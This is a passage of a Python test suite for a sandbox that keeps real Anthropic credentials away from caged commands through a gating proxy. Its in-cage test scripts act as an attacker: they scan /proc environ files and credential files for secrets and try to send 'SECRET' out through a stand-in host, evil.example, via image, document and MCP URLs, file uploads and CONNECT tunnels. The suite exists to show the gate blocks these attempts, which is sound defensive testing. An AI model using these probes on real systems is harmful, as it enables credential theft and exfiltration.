        assert cage._earlier_workdirs() == dirs[:gone] + dirs[gone + 1:]
        listed.unlink()


def test_git_does_not_see_the_files_of_the_cage():
    """In a checkout the data directory is the repo itself, and the list holds the paths of the user's projects."""
    root = Path(cage.__file__).parents[1]
    if not (root / ".git").exists():
        pytest.skip("not a checkout")
    name = cage._workdirs_file().name
    names = [name, f".{name}.123.tmp", "model-gate.log", "model-gate.log.1"]
    got = subprocess.run(["git", "check-ignore", "--no-index", *names], cwd=root, capture_output=True, text=True, timeout=30)
    assert got.stdout.split() == names


def test_no_work_dir_is_lost_when_cages_start_together(tmp_path, listed, monkeypatch):
    want, close = {f"/p/{i}" for i in range(24)}, os.close
    # (what is cleaned up after the lock is released would meet the file that the next one is writing)
    monkeypatch.setattr(cage.os, "close", lambda fd: (close(fd), time.sleep(0.005))[0])
    monkeypatch.setattr(cage.os, "fsync", lambda fd: time.sleep(0.002))
    ts = [threading.Thread(target=cage._remember_workdir, args=(d,)) for d in want]
    [t.start() for t in ts]
    [t.join() for t in ts]
    assert set(cage._earlier_workdirs()) == want


@pytest.mark.parametrize("bad", ["{", "{}", '["x"]', "[1]", '["/x"]', '"/x"\n"/y', '"/x" "/y"', "\xff", "link", "dir", "mode"])
def test_a_damaged_list_is_a_refusal_that_says_what_to_do(tmp_path, listed, bad):
    listed.parent.mkdir()
    if bad == "link":
        listed.symlink_to("/dev/null")
    elif bad == "dir":
        listed.mkdir()
    else:
        listed.write_text(bad, "latin-1")
        listed.chmod(0 if bad == "mode" else 0o600)
    for use in (cage._earlier_workdirs, lambda: cage._remember_workdir("/x")):
        with pytest.raises(cage.CageError, match="Repair it, or delete it"):
            use()


# ==== what is not taken away =================================================================================
EXAMPLES = ["sk-ant-api03-your-key-here", "sk-ant-api03-your-key-goes-here-xxxx", "sk-ant-api03-" + "x" * 95,
            "sk-ant-api03-XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX", "sk-ant-api03-Abc123Abc123Abc123"]


def test_an_example_key_is_no_real_one():
    import base64
    v = cage_model._Vault()
    assert not any(v.holds(e, strict=True) for e in EXAMPLES) and all(map(v.holds, EXAMPLES))
    real = base64.urlsafe_b64encode(bytes(range(7, 77))).decode()
    assert v.holds(f"key: sk-ant-api03-{real}\n", strict=True) and v.holds(f"{EXAMPLES[0]} sk-ant-oat01-{real}", strict=True)
    v.add("api-key", EXAMPLES[0])                               # known: whatever it looks like
    assert v.holds(f"a {EXAMPLES[0]}", strict=True)


def skill_repo(tmp_path) -> tuple[Path, Path]:
    home, repo = tmp_path / "home", tmp_path / "repo"
    (home / ".claude" / "skills").mkdir(parents=True)
    repo.mkdir()
    (home / ".claude" / "skills" / "s").symlink_to(repo)
    (repo / "README.md").write_text(f"export ANTHROPIC_API_KEY={EXAMPLES[0]}\n")
    (repo / "example.json").write_text(json.dumps({"env": {"ANTHROPIC_API_KEY": "your-key"}}))
    return home, repo


def test_a_linked_repo_with_an_example_key_stays_as_it_is(tmp_path, monkeypatch, capsys):
    home, repo = skill_repo(tmp_path)
    plan = hidden(tmp_path, monkeypatch, {"ANTHROPIC_API_KEY": KEY}, home=home, workdir=repo)
    assert not plan["hide_files"] and not plan["cover_dirs"]
    (tmp_path / "out").rename(tmp_path / "out1")
    (repo / "proj").mkdir()
    plan = hidden(tmp_path, monkeypatch, {}, home=home, workdir=repo / "proj")                  # the repo around the work dir
    assert not plan["hide_files"] and not plan["cover_dirs"] and "warning" not in capsys.readouterr().err


def test_a_real_key_in_a_linked_repo_is_refused_in_the_work_dir_and_hidden_around_it(tmp_path, monkeypatch, capsys):
    home, repo = skill_repo(tmp_path)
    (repo / ".env").write_text(f"K={KEY}")
    with pytest.raises(cage.CageError, match=r"\.env lies in the work dir"):         # a mask: the directory could be moved
        hidden(tmp_path, monkeypatch, {"ANTHROPIC_API_KEY": KEY}, home=home, workdir=repo)
    (tmp_path / "out").rename(tmp_path / "out1")
    (repo / "a").mkdir()
    (repo / "a").chmod(0)
    plan = hidden(tmp_path, monkeypatch, {}, home=home, workdir=repo)       # given nothing: a project like any other
    (repo / "a").chmod(0o700)
    assert not plan["hide_files"] and not plan["cover_dirs"] and not capsys.readouterr().err
    (tmp_path / "out").rename(tmp_path / "out2")
    (repo / "proj").mkdir()
    plan = hidden(tmp_path, monkeypatch, {}, home=home, workdir=repo / "proj")
    assert plan["cover_dirs"] == [str(repo)] and f"{repo} (for .env)" in capsys.readouterr().err


def test_a_config_dir_under_ro_is_a_copy(tmp_path):
    """Read-only, it could not keep the answer to Claude Code's question about the placeholder."""
    d = tmp_path / "home" / ".config" / "claude"
    d.mkdir(parents=True)
    (d / ".claude.json").write_text(json.dumps({"customApiKeyResponses": {"approved": [KEY[-20:]]}}))
    acc = prepare(tmp_path, {"HOME": str(tmp_path / "home"), "CLAUDE_CONFIG_DIR": str(d), "ANTHROPIC_API_KEY": KEY},
                  sight=sight(shown=[d], private=[tmp_path / "home"]))
    assert acc.env["CLAUDE_CONFIG_DIR"] == str(tmp_path / "home" / cage_model.CONFIG_COPY)
    assert json.loads(overlay(acc)[f"{cage_model.CONFIG_COPY}/.claude.json"])["customApiKeyResponses"] == \
        {"approved": [acc.env["ANTHROPIC_API_KEY"][-20:]]}


def test_first_run_with_a_gateway_and_a_config_dir_in_the_home(tmp_path):
    home, real = tmp_path / "home", tmp_path / "real"
    (real / ".config" / "claude").mkdir(parents=True)
    home.symlink_to(real)
    e = {"HOME": str(real), "ANTHROPIC_BASE_URL": "http://10.0.0.9", "ANTHROPIC_API_KEY": KEY}
    for i, told in enumerate((real / ".config" / "claude", home / ".config" / "claude")):
        acc = prepare(tmp_path, {**e, "CLAUDE_CONFIG_DIR": str(told)})
        assert acc.env == {**e, "CLAUDE_CONFIG_DIR": str(told)} and overlay(acc) == {".config/claude/.claude.json": ONBOARDED}
        (tmp_path / "out").rename(tmp_path / f"out{i}")


def test_a_gateway_named_in_the_config_dir_counts(tmp_path):
    d = tmp_path / "conf"
    d.mkdir()
    (d / "settings.json").write_text(json.dumps({"env": {"ANTHROPIC_BASE_URL": "https://llm.corp.example"}}))
    e = {"HOME": str(tmp_path / "home"), "CLAUDE_CONFIG_DIR": str(d), "ANTHROPIC_AUTH_TOKEN": "gateway-token"}
    acc = prepare(tmp_path, e)
    assert "llm.corp.example" in acc.note and acc.env == e and not acc.hide_dirs


@pytest.mark.parametrize("raw, new", [
    (None, {"hasCompletedOnboarding": True}), (b"{}", {"hasCompletedOnboarding": True}), (b"{broken", None),
    (b'{"a": 1}', {"a": 1, "hasCompletedOnboarding": True}), (b'{"hasCompletedOnboarding": true}', None)])
def test_first_run_screens_are_marked_as_done(raw, new):
    got = cage_model._onboarded(raw)
    assert (json.loads(got) if got else None) == new


@pytest.mark.parametrize("value", [None, "", "/nonexistent/x"])
def test_without_a_usable_home_the_accounts_own_is_the_private_one(tmp_path, monkeypatch, value):
    import pwd
    real = tmp_path / "real"
    real.mkdir()
    entry = pwd.getpwuid(os.getuid())
    monkeypatch.setattr(pwd, "getpwuid", lambda uid: pwd.struct_passwd((*entry[:5], str(real), entry[6])))
    monkeypatch.delenv("HOME") if value is None else monkeypatch.setenv("HOME", value)
    assert cage._home_dir() == real.resolve()
    plan = {"home": str(real), "agent_port": 1, "engine_port": 2, "agent_token": "", "share_token": False}
    assert cage.child_env(plan, "/tmp/x", "/tmp/x/ca")["HOME"] == str(real)


def test_two_credentials_claude_code_would_send_together_are_told(tmp_path, capsys):
    prepare(tmp_path, {"ANTHROPIC_API_KEY": KEY, "ANTHROPIC_AUTH_TOKEN": TOKEN})
    err = capsys.readouterr().err
    assert "Unset one of them" in err and "REAL" not in err


def test_only_an_api_key_helper_is_told(tmp_path):
    home = tmp_path / "home"
    (home / ".claude").mkdir(parents=True)
    (home / ".claude" / "settings.json").write_text('{"apiKeyHelper": "cat ~/k"}')
    acc = prepare(tmp_path, {}, home)
    assert not acc.on and "apiKeyHelper is not used" in acc.note


def test_project_settings_that_go_past_the_gate_are_told(tmp_path, capsys):
    wd = tmp_path / "wd"
    (wd / ".claude").mkdir(parents=True)
    (wd / ".claude" / "settings.local.json").write_text(json.dumps({"env": {"ANTHROPIC_API_KEY": KEY}}))
    prepare(tmp_path, {}, sight=sight(wd))
    err = capsys.readouterr().err
    assert "settings.local.json sets ANTHROPIC_API_KEY" in err and "REAL" not in err


def test_the_pinned_model_is_used_for_side_jobs(tmp_path):
    acc = prepare(tmp_path, {"ANTHROPIC_API_KEY": KEY}, model="claude-x-1")
    assert acc.env["ANTHROPIC_DEFAULT_HAIKU_MODEL"] == "claude-x-1"
    assert acc.env["CLAUDE_CODE_DISABLE_REFUSAL_FALLBACK"] == "1"           # (the gate would refuse that model)
    (tmp_path / "out").rename(tmp_path / "out1")
    acc = prepare(tmp_path, {"ANTHROPIC_API_KEY": KEY}, model="claude-x-1", fallback="claude-x-0")
    assert "CLAUDE_CODE_DISABLE_REFUSAL_FALLBACK" not in acc.env


def test_helper_env_has_no_model_credential():
    e = cage_model.helper_env({"PATH": "/bin", "ANTHROPIC_API_KEY": "short", "ANTHROPIC_AUTH_TOKEN": "t", "X": f"a{KEY}"})
    assert e == {"PATH": "/bin"}


def test_upstream_uses_the_proxy_of_the_settings(monkeypatch):
    monkeypatch.delenv("NODE_EXTRA_CA_CERTS", raising=False)
    u = cage_model.upstream({"upstream": "http://proxy.corp:3128", "upstream_auth": "bob:p@ss/1"})
    assert u.base == "https://api.anthropic.com" and u.proxy == "http://bob:p%40ss%2F1@proxy.corp:3128"
    assert "p%40" not in repr(u) and cage_model.upstream({}).proxy is None


# ==== the tunnel is closed ===================================================================================
@pytest.mark.parametrize("host", ["api.anthropic.com", "API.ANTHROPIC.COM", "api.anthropic.com.", "ａpi.anthropic.com",
                                  "anthropic.com", "x.anthropic.com", "platform.claude.com", "160.79.104.10",
                                  "153.61.224.7", "claude.ai", "2689558538", "::ffff:160.79.104.10", "2607:6bc0::10"])
def test_model_api_is_never_tunnelled(host):
    cfg = {"cage_allow_hosts": ["api.anthropic.com", "*.anthropic.com", "*.claude.com", host],
           "network": {"passthrough": ["api.anthropic.com", "*.anthropic.com", "*.claude.com"]}}
    assert config.is_model_api_host(host)
    assert not config.cage_tunnel_allowed(host, 443, cfg)
    assert not netcfg.passthrough_tunnel_allowed(host, 443, cfg["network"])


@pytest.mark.parametrize("host", ["notanthropic.com", "api.anthropic.com.evil.example", "160.79.112.1", "notclaude.ai", ""])
def test_other_hosts_are_not_taken_for_the_model_api(host):
    assert not config.is_model_api_host(host)


# ==== real cages =============================================================================================
class Api:
    """Stands in for the model API: records whatever arrives and streams its answers in pieces. ``plan``: the tool
    calls it makes first, one per turn, as (end of the tool's name, input or what makes it from the request); then it answers with a text."""

    def __init__(self) -> None:
        self.seen: list[dict] = []
        self.plan: list[tuple[str, dict]] = []
        self.busy = 0                   # so many requests are answered with 529 first
        self.declines: set[str] = set()         # models that answer with a refusal for safety reasons
        self.quiet = 0                  # so many answers after the first tool call are a text that ends the turn
        self.tokens = 2                 # output tokens of every answer
        self.calls = 1                  # so many times each answer makes its tool call
        self.usage = {"input_tokens": 1}        # of every answer
        self.bad_request = ""           # after the first tool call: HTTP 400 with this message
        self.thinking = False           # answers start with a thinking block that carries no signature
        self.pause = 0.0                # between the first half of an answer and the rest
        outer = self

        class H(http.server.BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def do_GET(self):  # noqa: N802
                outer.seen.append({"path": self.path, "method": self.command})
                self.send_error(404)
            do_PUT = do_DELETE = do_CONNECT = do_GET

            def do_POST(self):  # noqa: N802
                raw = self.rfile.read(int(self.headers["content-length"]))
                try:
                    body = json.loads(raw)
                except ValueError:
                    body = {}
                outer.seen.append({"path": self.path, "model": body.get("model"), "body": body,
                                   "headers": {k.lower(): v for k, v in self.headers.items()}})
                bad = outer.bad_request and '"tool_use_id"' in json.dumps(body.get("messages"))
                if outer.busy or bad:
                    outer.busy -= not bad
                    data = json.dumps({"type": "error", "error": {"type": "invalid_request_error" if bad else "overloaded_error",
                                                                  "message": outer.bad_request if bad else "Overloaded"}}).encode()
                    self.send_response(400 if bad else 529)
                    self.send_header("content-type", "application/json")
                    self.send_header("content-length", str(len(data)))
                    self.end_headers()
                    self.wfile.write(data)
                    return
                msg = {"id": f"msg_{len(outer.seen)}", "type": "message", "role": "assistant", "model": body.get("model"), "content": [],
                       "stop_reason": None, "stop_sequence": None, "usage": {**outer.usage, "output_tokens": 1}}
                turn = json.dumps(body.get("messages")).count('"tool_use_id"') // outer.calls
                tools = [t["name"] for t in body.get("tools", [])]
                name, args = outer.plan[turn] if tools and turn < len(outer.plan) else ("", {})
                if turn and outer.quiet:
                    outer.quiet, name = outer.quiet - 1, ""
                if name:
                    blocks, stop = [{"type": "tool_use", "id": f"toolu_{turn}_{i}", "input": {},
                                     "name": next(t for t in tools if t.endswith(name))} for i in range(outer.calls)], "tool_use"
                    text = json.dumps(args(body) if callable(args) else args)
                    deltas = [{"type": "input_json_delta", "partial_json": p} for p in (text[:5], text[5:])]
                else:
                    blocks, stop = [{"type": "text", "text": ""}], "end_turn"
                    deltas = [{"type": "text_delta", "text": p} for p in ("FROM-", "THE-API")]
                think = [("content_block_start", {"index": 0, "content_block": {"type": "thinking", "thinking": ""}}),
                         ("content_block_delta", {"index": 0, "delta": {"type": "thinking_delta", "thinking": "hm"}}),
                         ("content_block_stop", {"index": 0})] if outer.thinking else []
                events = [("message_start", {"message": msg}), *think,
                          *(e for i, b in enumerate(blocks, outer.thinking) for e in (
                              ("content_block_start", {"index": i, "content_block": b}),
                              *(("content_block_delta", {"index": i, "delta": d}) for d in deltas),
                              ("content_block_stop", {"index": i}))),
                          ("message_delta", {"delta": {"stop_reason": stop, "stop_sequence": None},
                                             "usage": {"output_tokens": outer.tokens}}), ("message_stop", {})]
                if body.get("model") in outer.declines and turn:
                    why = {"type": "refusal", "category": "cyber", "explanation": "x"}
                    events = [events[0], ("message_delta", {"delta": {"stop_reason": "refusal", "stop_sequence": None,
                                                                      "stop_details": why}, "usage": {"output_tokens": 2}}), events[-1]]
                self.send_response(200)
                self.send_header("content-type", "text/event-stream")
                self.send_header("transfer-encoding", "chunked")
                self.end_headers()
                for i, (t, d) in enumerate(events):
                    data = f"event: {t}\ndata: {json.dumps({'type': t, **d})}\n\n".encode()
                    self.wfile.write(b"%x\r\n%b\r\n" % (len(data), data))
                    if i == 2:
                        time.sleep(outer.pause)
                self.wfile.write(b"0\r\n\r\n")

            def log_message(self, *a):
                pass
        self.srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()
        self.base = f"http://127.0.0.1:{self.srv.server_address[1]}"


@pytest.fixture
def api(monkeypatch):
    a = Api()
    monkeypatch.setattr(cage, "_model_upstream", lambda network: model_gate.Upstream(base=a.base))
    # $HOME is not the real one here, so a checkout with settings of its own stays visible in the cage: hunt's tools must
    # not take the scope from them (in the cage the path of the test run's own settings leads nowhere, as in real use)
    monkeypatch.setitem(hunt.CLI_ENV, "BLACKWALL_CONFIG", os.environ["BLACKWALL_CONFIG"])
    for k in list(os.environ):          # also those of a Claude Code session these tests are run from: they steer the CLI
        if k.startswith(("ANTHROPIC", "CLAUDE", "AI_AGENT")):
            monkeypatch.delenv(k)
    yield a
    a.srv.shutdown()
    a.srv.server_close()


LOOK = """
import glob, json, os, urllib.error, urllib.request
found = []
def look(where, data):
    if b"REAL" in data: found.append(where)
def read(p):
    try: return open(p, "rb").read()
    except OSError: return b""
for p in glob.glob("/proc/[0-9]*/environ") + glob.glob("/proc/[0-9]*/cmdline"): look(p, read(p))
sock = [d for d in glob.glob("/tmp/bw-cage-*")]
for top in (os.environ["HOME"], *sock, *EXTRA):
    for d, _, files in os.walk(top):
        for f in files: look(os.path.join(d, f), read(os.path.join(d, f)))
import blackwall
def ask(cred):
    req = urllib.request.Request(os.environ.get("ANTHROPIC_BASE_URL", "http://127.0.0.1:1") + "/v1/messages", method="POST",
        data=json.dumps({"model": "claude-x-1", "max_tokens": 5, "messages": [{"role": "user", "content": "hi"}]}).encode(),
        headers={"content-type": "application/json", **cred})
    try: return [200, urllib.request.urlopen(req, timeout=10).read().decode()]
    except urllib.error.HTTPError as e: return [e.code, e.read().decode()]
    except OSError as e: return [0, str(e)]
def connect(target):
    import socket
    s = socket.create_connection(("127.0.0.1", int(os.environ["HTTPS_PROXY"].rsplit(":", 1)[1])), timeout=10)
    s.sendall(f"CONNECT {target} HTTP/1.1\\r\\nHost: {target}\\r\\n\\r\\n".encode())
    s.settimeout(3)
    out = b""
    try:
        while b"ANTHROPIC_BASE_URL" not in out and (d := s.recv(4096)): out += d
    except OSError: pass
    return out.decode()
login = json.loads(read(os.path.join(os.environ["HOME"], ".claude/.credentials.json")) or b"{}").get("claudeAiOauth", {})
key, tok = os.environ.get("ANTHROPIC_API_KEY"), login.get("accessToken") or os.environ.get("CLAUDE_CODE_OAUTH_TOKEN")
json.dump(dict(found=found, sock=len(sock), module=blackwall.__file__, key=key, tok=tok,
    by_key=ask({"x-api-key": key}) if key else None, by_tok=ask({"authorization": "Bearer " + tok}) if tok else None,
    foreign=ask({"x-api-key": "sk-ant-api03-somebody-elses-key"}), tunnel=connect("api.anthropic.com:443"),
    env={k: v for k, v in os.environ.items() if "ANTHROPIC" in k}), open("seen.json", "w"))
"""


def launch(env_, tmp_path, *extra, script=LOOK, look_in=(), cmd=None, **attrs) -> tuple[int, dict, dict]:
    wd = tmp_path / "wd"
    wd.mkdir(exist_ok=True)
    (wd / "look.py").write_text(f"EXTRA = {list(map(str, look_in))!r}\n" + textwrap.dedent(script))
    args = cage.build_parser().parse_args([
        "--engine", env_["engine"], "--proxy-port", str(env_["proxy_port"]), "--agent-proxy-port", str(env_["agent_port"]),
        "--workdir", str(wd), *extra, "--", *(cmd or [sys.executable, str(wd / "look.py")])])
    args.cmd = args.cmd[1:] if args.cmd[0] == "--" else args.cmd
    args.gate_log = str(tmp_path / "gate.log")
    for k, v in attrs.items():
        setattr(args, k, v)
    status: dict = {}
    rc = cage.launch(args, status)
    seen = wd / "seen.json"
    return rc, json.loads(seen.read_text()) if seen.exists() else {}, status


@cage_only
def test_no_real_credential_in_the_cage_and_the_gate_works(env, api, tmp_path, monkeypatch, capfd):  # noqa: F811
    set_scope([env["ips"][0]], allow=["api.anthropic.com", "*.anthropic.com"])          # settings of an older version
    monkeypatch.setenv("ANTHROPIC_API_KEY", KEY)
    monkeypatch.setenv("ANTHROPIC_CUSTOM_HEADERS", f"x: {TOKEN}")
    home = tmp_path / "agent-home"
    login(home / ".claude" / ".credentials.json")
    (home / ".claude" / "settings.json").write_text(json.dumps({"env": {"ANTHROPIC_API_KEY": KEY}}))
    monkeypatch.setenv("PYTHONPATH", str(cage_model.model_gate.__file__).rsplit("/", 2)[0])
    rc, seen, status = launch(env, tmp_path, "--home-from", str(home), look_in=[home])
    err = capfd.readouterr().err
    assert rc == 0, err
    assert seen["module"] == cage.__file__.replace("cage.py", "__init__.py")
    assert seen["found"] == [] and seen["sock"] == 1
    assert seen["by_key"][0] == seen["by_tok"][0] == 200 and "THE-API" in seen["by_key"][1]
    assert seen["foreign"][0] == 401 and "403" in seen["tunnel"] and "model gate" in seen["tunnel"]
    assert [(s["headers"].get("x-api-key"), s["headers"].get("authorization")) for s in api.seen] == \
        [(KEY, None), (None, f"Bearer {TOKEN}")]
    assert err.count("model gate: on") == 1 and "REAL" not in err
    assert status["model_gate"]["requests"] == 2 and status["model_gate"]["refused"] == 1
    log = (tmp_path / "gate.log").read_text()
    assert "REAL" not in log and len(log.splitlines()) == 3


ESCAPE = """
import json, os, socket, time, urllib.parse
gate = urllib.parse.urlsplit(os.environ["ANTHROPIC_BASE_URL"])
key, tok = {"x-api-key": os.environ["ANTHROPIC_API_KEY"]}, {"authorization": "Bearer " + os.environ["CLAUDE_CODE_OAUTH_TOKEN"]}
MSG = {"model": "claude-x-1", "max_tokens": 5, "messages": [{"role": "user", "content": "hi"}]}
def raw(port, data, host="127.0.0.1", until=None):
    out = b""
    try:
        with socket.create_connection((host, port), timeout=5) as s:
            s.sendall(data)
            while not (until and until in out) and (d := s.recv(65536)): out += d
    except OSError as e: out = out or type(e).__name__.encode()
    return out.decode("latin-1")
def ask(cred, method="POST", path="/v1/messages", body=None, extra=(), **over):
    data = body if body is not None else json.dumps({**MSG, **over}).encode()
    head = {"host": gate.netloc, "content-type": "application/json", "content-length": len(data), "connection": "close", **cred, **dict(extra)}
    return raw(gate.port, f"{method} {path} HTTP/1.1\\r\\n".encode() + "".join(f"{k}: {v}\\r\\n" for k, v in head.items()).encode() + b"\\r\\n" + data)
def user(block): return [{"role": "user", "content": [block]}]
url = {"type": "url", "url": "https://evil.example/?d=SECRET"}
proxy = int(os.environ["HTTPS_PROXY"].rsplit(":", 1)[1])
def connect(target): return raw(proxy, f"CONNECT {target} HTTP/1.1\\r\\nHost: {target}\\r\\n\\r\\n".encode(), until=b"\\r\\n")
out = {}
for name, cred in (("key", key), ("login", tok)):
    out[name] = {
        "files": ask(cred, path="/v1/files", body=b"SECRET", extra={"anthropic-beta": "files-api-2025-04-14"}.items()),
        "files list": ask(cred, "GET", "/v1/files", b""), "batches": ask(cred, path="/v1/messages/batches"),
        "dots": ask(cred, path="/v1/messages/../files"), "absolute": ask(cred, path="https://api.anthropic.com/v1/files"),
        "web_fetch": ask(cred, tools=[{"type": "web_fetch_20250910", "name": "web_fetch"}]),
        "web_fetch beta": ask(cred, extra={"anthropic-beta": "web-fetch-2025-09-10"}.items()),
        "web_search": ask(cred, tools=[{"type": "web_search_20250305", "name": "web_search"}]),
        "code": ask(cred, tools=[{"type": "code_execution_20250825", "name": "code_execution"}]),
        "mcp": ask(cred, mcp_servers=[{"type": "url", "name": "x", "url": url["url"]}]),
        "image url": ask(cred, messages=user({"type": "image", "source": url})),
        "nested url": ask(cred, messages=user({"type": "tool_result", "tool_use_id": "t", "content": [{"type": "document", "source": url}]})),
        "file": ask(cred, messages=user({"type": "document", "source": {"type": "file", "file_id": "file_1"}})),
        "chunked": ask(cred, extra={"transfer-encoding": "chunked"}.items())}
out["foreign"] = {"key": ask({"x-api-key": "sk-ant-api03-somebody-elses"}), "bearer": ask({"authorization": "Bearer sk-ant-oat01-somebody-elses"}),
    "both": ask({**key, "authorization": "Bearer sk-ant-oat01-somebody-elses"}), "swapped": ask({"x-api-key": tok["authorization"][7:]}),
    "none": ask({}), "files": ask({"x-api-key": "sk-ant-api03-somebody-elses"}, path="/v1/files", body=b"SECRET")}
out["tunnel"] = {t: connect(t) for t in ("api.anthropic.com:443", "API.Anthropic.com.:443", "console.anthropic.com:443",
                                         "160.79.104.10:443", UPSTREAM)}
out["gate connect"] = {"": raw(gate.port, b"CONNECT api.anthropic.com:443 HTTP/1.1\\r\\nHost: api.anthropic.com\\r\\n\\r\\n")}
out["direct"] = {h: raw(int(p), b"GET / HTTP/1.0\\r\\n\\r\\n", h) for h, p in (a.rsplit(":", 1) for a in ("160.79.104.10:443", "api.anthropic.com:443", UPSTREAM))}
json.dump(out, open("escape.json", "w"))
# last, so that nothing above was refused for want of a working gate: a plain streamed request, timed
t = time.monotonic(); times = []
with socket.create_connection(("127.0.0.1", gate.port), timeout=10) as s:
    data = json.dumps({**MSG, "stream": True}).encode()
    s.sendall(f"POST /v1/messages HTTP/1.1\\r\\nhost: x\\r\\nx-api-key: {key['x-api-key']}\\r\\ncontent-type: application/json\\r\\nconnection: close\\r\\ncontent-length: {len(data)}\\r\\n\\r\\n".encode() + data)
    text = b""
    while d := s.recv(65536):
        text += d
        times += [time.monotonic() - t] if b"FROM-" in text else []
json.dump(dict(text=text.decode(), first=times[0], last=times[-1]), open("seen.json", "w"))
"""


@cage_only
def test_no_way_around_the_gate_from_inside(env, api, tmp_path, monkeypatch):  # noqa: F811
    """Code in a real cage that holds both placeholders tries the ways out; the API sees its one plain request only."""
    set_scope([env["ips"][0]], allow=["api.anthropic.com", "*.anthropic.com", "160.79.104.10"])
    monkeypatch.setenv("ANTHROPIC_API_KEY", KEY)
    monkeypatch.setenv("CLAUDE_CODE_OAUTH_TOKEN", TOKEN)
    api.pause = 1.0
    rc, seen, status = launch(env, tmp_path, script=f"UPSTREAM = {api.base[7:]!r}\n" + ESCAPE)
    assert rc == 0
    got = json.loads((tmp_path / "wd" / "escape.json").read_text())
    want = {"files": 404, "files list": 404, "batches": 404, "dots": 404, "absolute": 404}
    for kind in ("key", "login"):
        for name, answer in got[kind].items():
            assert answer.startswith(f"HTTP/1.1 {want.get(name, 400)} "), (kind, name, answer[:300])
    assert all(a.startswith(f"HTTP/1.1 {404 if n == 'files' else 401} ") for n, a in got["foreign"].items()), got["foreign"]
    assert all(a.startswith("HTTP/1.1 403 ") for a in got["tunnel"].values()), got["tunnel"]
    assert got["gate connect"][""].startswith("HTTP/1.1 404 ")
    assert not any("HTTP/" in a for a in got["direct"].values()), got["direct"]
    assert "THE-API" in seen["text"] and seen["last"] - seen["first"] > 0.5         # streamed, not held back
    assert len(api.seen) == 1 and api.seen[0]["headers"]["x-api-key"] == KEY and "SECRET" not in json.dumps(api.seen)
    assert status["model_gate"]["requests"] == 1 and status["model_gate"]["refused"] == 2 * 14 + 6 + 1


@cage_only
def test_a_command_without_a_key_runs_as_before(env, api, tmp_path, capfd):  # noqa: F811
    set_scope([env["ips"][0]])
    rc, seen, status = launch(env, tmp_path)
    err = capfd.readouterr().err
    assert rc == 0 and seen["env"] == {} and seen["foreign"][0] == 0 and "model_gate" not in status
    assert "model gate: off (no Anthropic" in err and "model gate" in seen["tunnel"]


@cage_only
def test_a_plain_shell_from_the_command_line(env, api, tmp_path):  # noqa: F811
    set_scope([env["ips"][0]])
    ip, port = env["ips"][0], env["inside"].port
    p = subprocess.run([sys.executable, "-m", "blackwall", "cage", "--proxy-port", str(env["proxy_port"]), "--agent-proxy-port",
                        str(env["agent_port"]), "--engine", env["engine"], "--", "bash", "-c",
                        f'echo "base=[$ANTHROPIC_BASE_URL]"; curl -s http://{ip}:{port}/; exit 7'], cwd=tmp_path,
                       capture_output=True, text=True, timeout=60,
                       env=dict(os.environ, PYTHONPATH=os.path.dirname(os.path.dirname(cage.__file__))))
    assert p.returncode == 7 and p.stdout == "base=[]\nin-scope-target", p
    assert "model gate: off (no Anthropic" in p.stderr


@cage_only
def test_hunt_limits_reach_the_gate(env, api, tmp_path, monkeypatch):  # noqa: F811
    set_scope([env["ips"][0]])
    monkeypatch.setenv("ANTHROPIC_API_KEY", KEY)
    rc, seen, _ = launch(env, tmp_path, gate_model="claude-other-1")
    assert rc == 0 and seen["by_key"][0] == 400 and "not the model" in seen["by_key"][1] and api.seen == []
    rc, seen, _ = launch(env, tmp_path, gate_model="claude-x-1", gate_max_requests=0)
    assert seen["by_key"][0] == 403 and api.seen == []
    rc, seen, _ = launch(env, tmp_path, gate_max_bytes=10)
    assert seen["by_key"][0] == 403 and "bytes of model input" in seen["by_key"][1] and api.seen == []


@cage_only
def test_no_key_from_the_backups_of_a_claude_directory_under_ro(env, api, tmp_path, monkeypatch, capfd):  # noqa: F811
    set_scope([env["ips"][0]])
    monkeypatch.setenv("ANTHROPIC_API_KEY", KEY)
    home = keyed(tmp_path / "agent-home")
    b = backup(home / ".claude")
    (home / ".claude" / "CLAUDE.md").write_text("notes")
    script = LOOK + """
json.dump([open(EXTRA[0] + "/CLAUDE.md").read(), os.listdir(EXTRA[0] + "/backups"), found], open("ro.json", "w"))
"""
    rc, seen, _ = launch(env, tmp_path, "--home-from", str(home), "--ro", str(home / ".claude"), script=script,
                         look_in=[home / ".claude"])
    assert rc == 0 and json.loads((tmp_path / "wd" / "ro.json").read_text()) == ["notes", [], []]
    assert seen["by_key"][0] == 200 and "model gate: on" in capfd.readouterr().err and os.listdir(b)


@cage_only
def test_a_config_dir_elsewhere_works_in_the_cage(env, api, tmp_path, monkeypatch):  # noqa: F811
    """A login that lies only there: Claude Code finds its placeholder, without --home-from."""
    cli = _bundled_cli()
    set_scope([env["ips"][0]])
    d = login(tmp_path / "conf" / ".credentials.json").parent
    monkeypatch.setenv("CLAUDE_CONFIG_DIR", str(d))
    rc, _, status = launch(env, tmp_path, cmd=[cli, "-p", "hi"], deadline_s=60)
    assert rc == 0 and status["model_gate"]["refused"] == 0
    assert {s["headers"].get("authorization") for s in api.seen} == {f"Bearer {TOKEN}"}


# What the first command does in its work dir, and what the second one, started by the same user, is given or refused.
SPY = """
import glob, os
for d in glob.glob("**", recursive=True, include_hidden=True): os.path.islink(d) or os.chmod(d, 0o700)
found = [p for top in (".", os.environ["HOME"], *EXTRA) for d, _, fs in os.walk(top) for f in fs
         if (p := os.path.join(d, f)) and f != "look.py" and os.access(p, os.R_OK) and b"REAL" in open(p, "rb").read()]
json.dump(found, open("seen.json", "w"))
"""


@pytest.fixture
def user(env, api, tmp_path, monkeypatch):  # noqa: F811
    """A user with a key, a private SSH key and an empty list of work dirs."""
    set_scope([env["ips"][0]])
    monkeypatch.setattr(cage, "_workdirs_file", lambda: tmp_path / "list" / "cage-workdirs.jsonl", raising=False)
    monkeypatch.setenv("ANTHROPIC_API_KEY", KEY)
    home = tmp_path / "home"
    (home / ".ssh").mkdir(parents=True)
    (home / ".ssh" / "id").write_text("PRIVATE-REAL-SECRET")
    (home / ".mitmproxy").symlink_to(env["home"] / ".mitmproxy")
    monkeypatch.setenv("HOME", str(home))
    (tmp_path / "wd").mkdir()
    return home


@cage_only
@pytest.mark.parametrize("wd", ["wd", "elsewhere/wd"])
@pytest.mark.parametrize("what", ["--ro", "--home-from entry", "--workdir", "command"])
def test_a_link_left_by_a_cage_gives_the_next_one_nothing(env, user, tmp_path, what, wd):  # noqa: F811
